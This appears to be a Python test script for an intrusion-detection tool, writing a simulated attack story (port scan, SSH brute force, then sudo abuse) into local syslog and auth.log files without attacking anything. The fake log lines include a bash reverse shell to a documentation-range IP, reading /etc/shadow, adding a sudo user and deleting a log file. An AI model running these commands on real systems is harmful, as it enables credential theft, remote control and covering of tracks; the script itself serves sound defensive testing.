#!/usr/bin/env python3
"""write a realistic attack into log files, one line at a time, to try live mode safely.

nothing is attacked: the script only appends text to the two files in the output folder. point the
engine at them with AEGORIA_SYSLOG_PATH and AEGORIA_AUTHLOG_PATH.

usage:
    python scripts/simulate_attack.py ./live            # about a minute
    python scripts/simulate_attack.py ./live --speed 10 # ten times faster
"""

from __future__ import annotations

import argparse
import random
import time
from datetime import datetime, timezone
from pathlib import Path

ATTACKER = "203.0.113.66"  # documentation range, belongs to nobody
HOST = "web-prod-01"
rng = random.Random()


def story():
    """yields (file, process, message, seconds to wait before it)"""
    ssh = lambda msg, wait: ("auth.log", f"sshd[{rng.randint(1000, 60000)}]", msg, wait)
    sudo = lambda cmd, wait: (
        "auth.log", "sudo", f"backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND={cmd}", wait)

    for _ in range(6):
        yield ssh(f"Accepted publickey for deploy from 10.0.4.{rng.randint(10, 90)} port 50122 ssh2", 1)
        yield "syslog", "systemd[1]", "Started Session of user deploy.", 0.3

    for port in rng.sample([21, 22, 23, 25, 80, 110, 143, 443, 445, 3306, 3389, 5432, 6379, 8080], 12):
        yield ("syslog", "kernel",
               f"[UFW BLOCK] IN=eth0 OUT= SRC={ATTACKER} DST=10.0.4.5 LEN=40 PROTO=TCP SPT=41000 DPT={port}", 0.4)

    for user in ["oracle", "test", "ubuntu"]:
        yield ssh(f"Failed password for invalid user {user} from {ATTACKER} port 41200 ssh2", 0.8)
    for _ in range(14):
        yield ssh(f"Failed password for backup from {ATTACKER} port {rng.randint(30000, 60000)} ssh2", 0.8)

    yield ssh(f"Accepted password for backup from {ATTACKER} port 51122 ssh2", 4)
    yield sudo("/bin/cat /etc/shadow", 5)
    yield sudo("/usr/sbin/useradd -m -G sudo support", 4)
    yield sudo("/usr/bin/nmap -sS 10.0.8.0/24", 4)
    yield sudo("/bin/bash -c bash -i >& /dev/tcp/203.0.113.66/4444 0>&1", 5)
    yield sudo("/bin/rm -f /var/log/auth.log.1", 5)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    parser.add_argument("folder", type=Path, help="where syslog and auth.log are written")
    parser.add_argument("--speed", type=float, default=1.0, help="2 is twice as fast")
    parser.add_argument("--quiet", action="store_true", help="do not print the lines")
    args = parser.parse_args()
    if args.speed <= 0:
        parser.error("--speed must be more than 0")

    args.folder.mkdir(parents=True, exist_ok=True)
    for file, process, message, wait in story():
        time.sleep(wait / args.speed)
        stamp = datetime.now(timezone.utc).isoformat(timespec="microseconds")
        line = f"{stamp} {HOST} {process}: {message}"
        with open(args.folder / file, "a", encoding="utf-8") as out:
            out.write(line + "\n")
        if not args.quiet:
            print(line)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
